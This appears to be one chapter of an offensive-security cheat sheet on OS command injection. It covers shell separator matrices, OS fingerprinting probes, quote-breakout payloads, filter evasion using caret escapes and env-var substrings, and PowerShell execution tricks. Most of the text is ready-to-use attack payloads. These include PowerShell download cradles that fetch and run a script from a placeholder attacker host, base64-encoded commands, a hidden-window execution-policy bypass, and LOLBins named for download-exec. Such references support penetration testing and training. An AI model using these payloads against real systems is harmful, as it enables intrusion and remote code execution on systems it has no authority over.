# Separators, Metacharacters & Shells

Which character breaks out depends entirely on **which shell/parser** re-reads your
input. Fingerprint the shell first, then pick separators from the right column.
Foundation: [PortSwigger — command separators](https://portswigger.net/web-security/os-command-injection).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## §1 — Separator / metacharacter matrix

| Char | Name | sh/bash (Unix) | cmd.exe (Win) | PowerShell | Behaviour |
|------|------|:--:|:--:|:--:|-----------|
| `;` | semicolon | ✅ | ❌ | ✅ | sequential, unconditional |
| `\n` (`%0a`) | newline | ✅ | ⚠️ | ✅ | statement end (Unix: like `;`) |
| `\r` (`%0d`) | CR | ⚠️ | ⚠️ | ⚠️ | sometimes line end; pair as `%0d%0a` |
| `&` | ampersand | ✅ (bg) | ✅ | ⚠️ | run both; Unix backgrounds first |
| `&&` | logical AND | ✅ | ✅ | ✅ (PS7) | second runs iff first succeeds |
| `\|` | pipe | ✅ | ✅ | ✅ | stdout→stdin; both run |
| `\|\|` | logical OR | ✅ | ✅ | ✅ (PS7) | second runs iff first fails |
| `` ` `` | backtick | ✅ (subst) | ❌ | ❌ | inline command substitution |
| `$( )` | dollar-paren | ✅ (subst) | ❌ | ⚠️ `$()` is subexpr | inline substitution |
| `( )` | subshell | ✅ | ⚠️ grouping | ✅ | grouping |
| `<` `>` | redirection | ✅ | ✅ | ✅ | file in/out (spaceless args, oracles) |
| `%0a` | encoded LF | ✅ | ⚠️ | ✅ | the newline trick over HTTP |

**Shared (Windows + Unix):** `&`, `&&`, `|`, `||`.
**Unix-only:** `;`, newline, backtick, `$( )`.
⚑ `;` does **nothing** on `cmd.exe` — a classic reason "it's not vulnerable" is wrong
on Windows. Use `&`/`|` there.

---

## §2 — Fingerprinting the shell / OS

Send one probe and read the tell:

```
‹orig›& ver               # Windows cmd prints a version banner
‹orig›; uname -a          # Unix prints kernel
‹orig›; echo %OS%         # Windows: "Windows_NT"; Unix: literal "%OS%"
‹orig›; echo $0           # Unix: sh/bash/dash name
```
- Blind? Use timing with each dialect: `& ping -n 10 127.0.0.1 &` (Win) vs
  `; ping -c 10 127.0.0.1` (Unix) — whichever delays tells you the OS.
- `/bin/sh` is often **dash**, not bash: `$'\x..'`, `<<<`, `{a,b}` brace expansion and
  `/dev/tcp` may **not** work. If a bashism fails, explicitly invoke bash:
  `bash -c '…'`.

---

## §3 — Unix shells (sh / dash / bash / zsh)

**Separators & chaining** (`03` §B): `;` `|` `||` `&` `&&` newline.
**Inline substitution:** `` `cmd` `` and `$(cmd)` — these run *within* a larger
argument, ideal when your input is wrapped (`ping -c4 "‹HERE›"`).

**Breakout from inside quotes** (`03` §C):
```
double-quoted  cmd "‹HERE›"   →   "; id; "          "; id #
single-quoted  cmd '‹HERE›'   →   '; id; '          '; id #
backtick        `…‹HERE›…`     →   add a backtick:  `id`` or x`id`
$()             $(…‹HERE›…)    →   x);id;#
```
⚑ Inside **single quotes** nothing expands — you *must* close the quote first (`'`);
`$(…)`/backtick/`$VAR` are literal until you do.
⚑ Inside **double quotes**, `$(…)`, backticks and `$VAR` still expand — you can often
inject *without* closing the quote:
```
cmd "‹HERE›"   →   $(id)        `id`        ${IFS}
```

**bash-only niceties** (fail on dash): `/dev/tcp/host/port` sockets, `<<<` here-string,
`$'\x..'` ANSI-C quoting, process substitution `<(…)`, `{a,b,c}` brace expansion,
`${var:0:1}` substrings. When `/bin/sh`→dash, wrap in `bash -c "…"`.

---

## §4 — Windows `cmd.exe`

**Separators:** `&` (both run), `&&` (AND), `||` (OR), `|` (pipe). **No `;`, no
backticks, no `$()`.**
```
127.0.0.1 & whoami       127.0.0.1 && whoami       x || whoami       127.0.0.1 | more
```

**Quoting & escaping:**
- `^` is the escape/continuation char and a no-op before normal chars — use it to
  break keyword blacklists: `who^ami`, `p^ing`.
- `"` groups; to break out of a quoted arg: `" & whoami & "`.
- `%VAR%` expands env vars; delayed expansion `!VAR!` with `cmd /v:on`.

**Substring obfuscation** (dodge literal filters) — slice env vars:
```
%PROGRAMFILES:~10,-5%          → a substring of "C:\Program Files"
%CommonProgramFiles:~10,-18%
ping %PROGRAMFILES:~10,-5%127.0.0.1
```

**Env/path tricks:** `%COMSPEC%` = path to cmd.exe; call another interpreter
(`cscript`, `wscript`, `mshta`, `rundll32`, `regsvr32`, `certutil`, `bitsadmin`) as
LOLBins for download-exec (`03` §I7).

---

## §5 — PowerShell

**Separators:** `;` (sequential), `|` (pipe), and in PS7 `&&`/`||`. A sink that runs
`powershell -Command "…‹HERE›…"` is injectable with `;`/`|`.
```
127.0.0.1; whoami         127.0.0.1 | Out-String; whoami
```

**Execution primitives:**
- `IEX` / `Invoke-Expression` runs a string as code — the download-cradle core:
  ```
  IEX(New-Object Net.WebClient).DownloadString('http://‹YOUR-HOST›/a.ps1')
  IEX(iwr 'http://‹YOUR-HOST›/a.ps1' -UseBasicParsing)
  ```
- `-EncodedCommand`/`-enc` takes **base64 of UTF-16LE** — bypasses quoting and most
  char filters:
  ```powershell
  [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('iex(...)') )
  powershell -enc ‹that-base64›
  ```
- `&` is the **call operator** (not background): `& 'C:\path\app.exe' arg`.
- Bypass execution policy noise: `powershell -nop -ep bypass -w hidden -c "…"`.

⚑ WorstFit: full-width quotes/pipes can be best-fit-mapped to ASCII by the Windows
ANSI layer *after* a filter runs — see `05` and
[Orange Tsai — WorstFit](https://blog.orange.tw/posts/2025-01-worstfit-unveiling-hidden-transformers-of-windows-ansi/).

---

## §6 — Picking the breakout fast

1. **Which OS/shell?** (`§2`) — this decides `;`/`$()` (Unix) vs `&`/`^` (Windows).
2. **Am I inside quotes?** (`§3`) — double-quote context lets you inject `$(…)`
   *without* closing; single-quote forces a `'` first.
3. **Metachars filtered?** → newline `%0a`, then `05` (spaceless, char-construction).
4. **Metachars truly inert (argv sink)?** → not a separator problem — go to `07`
   (argument injection).

> Fingerprint before firing. One `uname`/`ver` probe (or a dialect-specific `ping`
> delay when blind) saves a dozen mis-aimed payloads and a WAF ban.
